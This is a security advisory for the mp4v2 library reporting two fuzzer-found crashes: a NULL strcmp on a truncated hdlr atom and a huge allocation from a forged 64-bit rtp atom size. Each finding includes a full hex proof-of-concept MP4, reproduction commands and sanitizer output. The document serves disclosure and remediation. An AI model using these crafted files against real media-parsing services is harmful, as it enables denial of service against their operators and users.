# mp4v2

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-190, CWE-476
**Upstream report**: [#98](https://github.com/TechSmith/mp4v2/issues/98), [#99](https://github.com/TechSmith/mp4v2/issues/99)
**Evidence type**: UBSAN, ASAN

---


## Finding 1: NULL pointer dereference in MP4File::GenerateTracks(): strcmp called on a NULL hdlr handlerType property

- **Severity**: high
- **CWE**: CWE-476
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `src/mp4file.cpp:472 in mp4v2::impl::MP4File::GenerateTracks()`

**Root cause.** A crafted MP4 leaves the trak.mdia.hdlr.handlerType string property (MP4StringProperty, fixed length 4) with an internal value of NULL after parsing: the MP4StringProperty constructor initializes m_values[0] to NULL, and these POCs shrink the hdlr atom size to 0x0c (path 1, 550B) or 0x0d (path 2, 584B) so the hdlr payload has only 4/5 bytes; MP4HdlrAtom::Read's ReadProperties(0,5) needs ~24 bytes to fully read version+flags/reserved1/handlerType/reserved2, so it throws at the atom end boundary and handlerType's m_values[0] is never assigned. Then MP4File::GenerateTracks() (src/mp4file.cpp:472) iterates over every trak, obtains a non-NULL pTypeProperty via FindProperty, but calls strcmp(pTypeProperty->GetValue(), MP4_HINT_TRACK_TYPE) without checking GetValue() for NULL. GetValue() returns NULL, so strcmp(NULL, "hint") triggers a UBSAN nonnull-attribute violation and traps (SIGILL, exit 132; register rdi=0x0 confirms the first strcmp argument is NULL); in a release build this is an equivalent NULL-pointer-dereference SIGSEGV. The input is fully controlled by file content, so any untrusted MP4 triggers it reliably.

**Impact.** Parsing any untrusted MP4 crashes the process: under a UBSAN build the process dies with SIGILL (exit 132), while in a release build strcmp(NULL, "hint") dereferences address 0 and SIGSEGVs. This is a reliably reproducible memory-safety NULL-pointer-dereference defect with practical impact of denial of service (DoS): the attacker needs no precondition beyond getting a victim process that uses mp4v2 to parse a malicious MP4 (automatic browser parsing, email attachment, CDN media URL, upload service, etc.). Because the defect is a single read near address 0 followed by a crash, it provides no write primitive, no control-flow hijacking and no information disclosure, so it cannot be escalated to arbitrary code execution (RCE).

**Remediation.** 1) Minimal fix: check GetValue() for NULL before strcmp in GenerateTracks(), e.g. if (const char* t = pTypeProperty->GetValue()) { if (!strcmp(t, MP4_HINT_TRACK_TYPE)) ... }, treating NULL as a normal track or skipping that trak; 2) Root fix: MP4HdlrAtom::Read should treat an undersized hdlr atom (payload shorter than the sum of the required fields) as invalid and throw, so no uninitialized string property is left behind; 3) Audit globally: other call sites in mp4file.cpp that pass property->GetValue() straight into strcmp/strcasecmp (e.g. the same pattern near lines 948/956) need the same NULL check. Regression-test with this harness under sanitizers.

**Reproduction.**

- PoC file: `crash_hdlr_null_strcmp_SIGILL.bin`
- Exit code: `132`

```
Running LLVMFuzzerInitialize ...
continue...
AddressSanitizer:DEADLYSIGNAL
=================================================================
==2214669==ERROR: AddressSanitizer: ILL on unknown address 0x5618f9788a23 (pc 0x5618f9788a23 bp 0x7fff468a3ff0 sp 0x7fff468a3f20 T0)
    #0 0x5618f9788a23 in __clang_trap_msg$Undefined Behavior Sanitizer$Passing null pointer as an argument which is declared to never be null /src/workspace/src/mp4file.cpp
    #1 0x5618f9788a23 in mp4v2::impl::MP4File::GenerateTracks() /src/workspace/src/mp4file.cpp
    #2 0x5618f977de45 in mp4v2::impl::MP4File::ReadFromFile() /src/workspace/src/mp4file.cpp:434:5
    #3 0x5618f977c114 in mp4v2::impl::MP4File::Read(char const*, MP4FileProvider_s const*) /src/workspace/src/mp4file.cpp:98:5
    #4 0x5618f97398ec in MP4ReadProvider /src/workspace/src/mp4.cpp:133:16
    #5 0x5618f972bfb2 in LLVMFuzzerTestOneInput /src/workspace/harness.c:130:23
    #6 0x5618f98e6749 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #7 0x5618f98e6549 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #8 0x5618f98e60eb in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
==2214669==Register values:
rax = 0x0000000000002400  rbx = 0x00007fff468a3f20  rcx = 0x00005618fa3ee430  rdx = 0x0000000000000001
rdi = 0x0000000000000000  rsi = 0x0000000000000001  rbp = 0x00007fff468a3ff0  rsp = 0x00007fff468a3f20
SUMMARY: AddressSanitizer: ILL /src/workspace/src/mp4file.cpp in __clang_trap_msg$Undefined Behavior Sanitizer$Passing null pointer as an argument which is declared to never be null
==2214669==ABORTING
```

**Reproducer command.**

```bash
# standalone reproduction (no need for this server, the POC is embedded in this report trigger_paths.poc_hex):
# 1) restore the trigger input from poc_hex (choose one of the two paths):
xxd -r -p <(echo '0000001c6674797069736f6d0000000069736f6d69736f326d703431000000186d64617441414141414141414141414141414141000001f26d6f6f760000006c6d766864000000000000000000000000000003e80000000000010000010000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000010000017e7472616b0000005c746b68640000000000000000000000000000000100000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000011a6d646961000000206d646864000000000000000000000000000003e800000000000000000000000c68646c7200000000000000e66d696e6600000014766d68640000000000000000000000000000002464696e660000001c6472656600000000000000010000000c75726c2000000001000000a67374626c00000042737473640000000000000001000000326d7034610000000000000001000000000000000000020010000000000000ac440000000e657364730000000003000000001873747473000000000000000100000001000003e80000001c737473630000000000000001000000010000000100000001000000147374737a000000000000001000000000000000147374636f000000000000000100000024') poc_vuln1.m4a
# or directly: python3 -c "import binascii;open('poc_vuln1.m4a','wb').write(binascii.unhexlify('<poc_hex above>'))"
# 2) build the mp4v2 fuzzer (see oss-fuzz-build.sh: AFL++ 4.34a toolchain + ASAN/UBSAN -fno-sanitize-recover=all):
#    afl-clang-fast++ -std=c++11 -DMP4V2_USE_STATIC_LIB -I<mp4v2>/include <mp4v2>/harness.c <libmp4v2.a> <libAFLDriver.a> -lpthread -o mp4v2_read_fuzzer
# 3) run (crash file as argv[1], equivalent to afl-fuzz @@ replay):
ASAN_OPTIONS=handle_sigill=1:symbolize=1 ./mp4v2_read_fuzzer poc_vuln1.m4a
# expected: UBSAN nonnull-attribute violation report (under handle_sigill ASAN prints ILL + __clang_trap_msg, exit 1); a native UBSAN build directly SIGILL (exit 132)
```

---

## Finding 2: Uncontrolled huge allocation in MP4RtpAtom::ReadHntiType(): MP4Malloc(size+1) without upper-bound check (ASAN allocation-size-too-big)

- **Severity**: high
- **CWE**: CWE-789
- **Sanitizer**: AddressSanitizer
- **Location**: `src/atom_rtp.cpp:128 in mp4v2::impl::MP4RtpAtom::ReadHntiType()`

**Root cause.** In the udta->hnti->rtp atom chain, the rtp atom size field is set to 1 (per the MP4 spec, size==1 means the real 64-bit extended size follows in the next 8 bytes); the extended size is set to 0xfffffffffffffffd, so the parser believes the rtp atom's end lies far beyond the actual file content. MP4RtpAtom::ReadHntiType() (src/atom_rtp.cpp:128) first reads the first two properties via ReadProperties(0,1), then computes the sdp string length as size = GetEnd() - m_File.GetPosition() (~0xffffffffffffffe9) and, without any upper-bound validation, executes char* data = (char*)MP4Malloc(size + 1). This POC makes size+1 = 0xffffffffffffffea (~1.8e19 bytes); ASAN reports allocation-size-too-big and aborts (exit 1). In a non-ASAN release build this is equivalent to requesting 1.8e19 bytes -> malloc returns NULL -> ASSERT(data != NULL) aborts (debug) or ReadBytes(NULL, size) crashes, or the OOM killer kills the process. The size is fully determined by a fuzz-controlled 64-bit atom size field.

**Impact.** Parsing an MP4 containing a malicious hnti/rtp atom triggers a huge allocation request: under ASAN it aborts immediately with allocation-size-too-big (exit 1); in a non-ASAN build, malloc(1.8e19) returns NULL and the code hits ASSERT(data != NULL) (debug) or continues to read/write through NULL (release), or the OOM killer terminates the process. The practical impact is resource-exhaustion denial of service (DoS)/process crash with no precondition; a single 180-byte crafted file triggers it reliably. The defect provides no controllable out-of-bounds write or control-flow hijacking, so it cannot be escalated to RCE.

**Remediation.** 1) Minimal fix: in ReadHntiType(), validate size before MP4Malloc: if size exceeds a sane upper bound (remaining file size, or the rtp atom's own remaining length), treat the file as malformed and throw; also NULL-check the MP4Malloc result. 2) Root fix: constrain size = GetEnd() - GetPosition() in MP4RtpAtom::Read/ReadHntiType to be no larger than min(declared rtp atom size, actual file size), preventing a 64-bit delta from amplifying into a huge allocation. 3) Audit globally: apply the same validation to other call sites that pass controllable deltas like "GetEnd() - GetPosition()" into MP4Malloc/MP4Realloc (e.g. the same pattern at mp4file.cpp:3148 GetTrackAtomData). Regression-test with this harness under sanitizers.

**Reproduction.**

- PoC file: `crash_hnti_rtp_alloc_ASAN_alloc_size_too_big.bin`
- Exit code: `1`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==2216069==ERROR: AddressSanitizer: requested allocation size 0xffffffffffffffea (0x7f0 after adjustments for alignment, red zones etc.) exceeds maximum supported size of 0x10000000000 (thread T0)
    #0 0x55b97a718084 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x55b97a764f26 in mp4v2::impl::MP4Malloc(unsigned long) /src/workspace/src/mp4util.h:56:15
    #2 0x55b97a8ca1cf in mp4v2::impl::MP4RtpAtom::ReadHntiType() /src/workspace/src/atom_rtp.cpp:128:25
    #3 0x55b97a8c9d2b in mp4v2::impl::MP4RtpAtom::Read() /src/workspace/src/atom_rtp.cpp:109:9
    #4 0x55b97a79aaf3 in mp4v2::impl::MP4Atom::ReadAtom(mp4v2::impl::MP4File&, mp4v2::impl::MP4Atom*) /src/workspace/src/mp4atom.cpp:202:10
    #5 0x55b97a79ddf0 in mp4v2::impl::MP4Atom::ReadChildAtoms() /src/workspace/src/mp4atom.cpp:451:31
    #6 0x55b97a79c6be in mp4v2::impl::MP4Atom::Read() /src/workspace/src/mp4atom.cpp:247:11
    #7 0x55b97a8b9481 in mp4v2::impl::MP4HntiAtom::Read() /src/workspace/src/atom_hnti.cpp:44:14
    #8 0x55b97a79aaf3 in mp4v2::impl::MP4Atom::ReadAtom(mp4v2::impl::MP4File&, mp4v2::impl::MP4Atom*) /src/workspace/src/mp4atom.cpp:202:10
    #9 0x55b97a79ddf0 in mp4v2::impl::MP4Atom::ReadChildAtoms() /src/workspace/src/mp4atom.cpp:451:31
    #10 0x55b97a79c6be in mp4v2::impl::MP4Atom::Read() /src/workspace/src/mp4atom.cpp:247:11
    #11 0x55b97a79aaf3 in mp4v2::impl::MP4Atom::ReadAtom(mp4v2::impl::MP4File&, mp4v2::impl::MP4Atom*) /src/workspace/src/mp4atom.cpp:202:10
    #12 0x55b97a79ddf0 in mp4v2::impl::MP4Atom::ReadChildAtoms() /src/workspace/src/mp4atom.cpp:451:31
    #13 0x55b97a79c6be in mp4v2::impl::MP4Atom::Read() /src/workspace/src/mp4atom.cpp:247:11
    #14 0x55b97a79aaf3 in mp4v2::impl::MP4Atom::ReadAtom(mp4v2::impl::MP4File&, mp4v2::impl::MP4Atom*) /src/workspace/src/mp4atom.cpp:202:10
    #15 0x55b97a79ddf0 in mp4v2::impl::MP4Atom::ReadC
```

**Reproducer command.**

```bash
# standalone reproduction (no need for this server, the POC is embedded in this report trigger_paths.poc_hex):
# 1) restore the trigger input from poc_hex:
xxd -r -p <(echo '0000001c6674797069736f6d0000000069736f6d69736f326d703431000000986d6f6f760000006c6d766864000000000000000000000000000003e800000000000100000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000100000024756474610000001c686e74690000000172747020fffffffffffffffd73647020') poc_vuln2.m4a
# or directly: python3 -c "import binascii;open('poc_vuln2.m4a','wb').write(binascii.unhexlify('<poc_hex above>'))"
# 2) build the mp4v2 fuzzer (same as VULN-001, AFL++ 4.34a toolchain + ASAN/UBSAN):
#    afl-clang-fast++ -std=c++11 -DMP4V2_USE_STATIC_LIB -I<mp4v2>/include <mp4v2>/harness.c <libmp4v2.a> <libAFLDriver.a> -lpthread -o mp4v2_read_fuzzer
# 3) run (crash file as argv[1], equivalent to afl-fuzz @@ replay):
./mp4v2_read_fuzzer poc_vuln2.m4a
# expected: ASAN reports requested allocation size 0xffffffffffffffea ... allocation-size-too-big, exit 1 (SIGABRT)
```

---
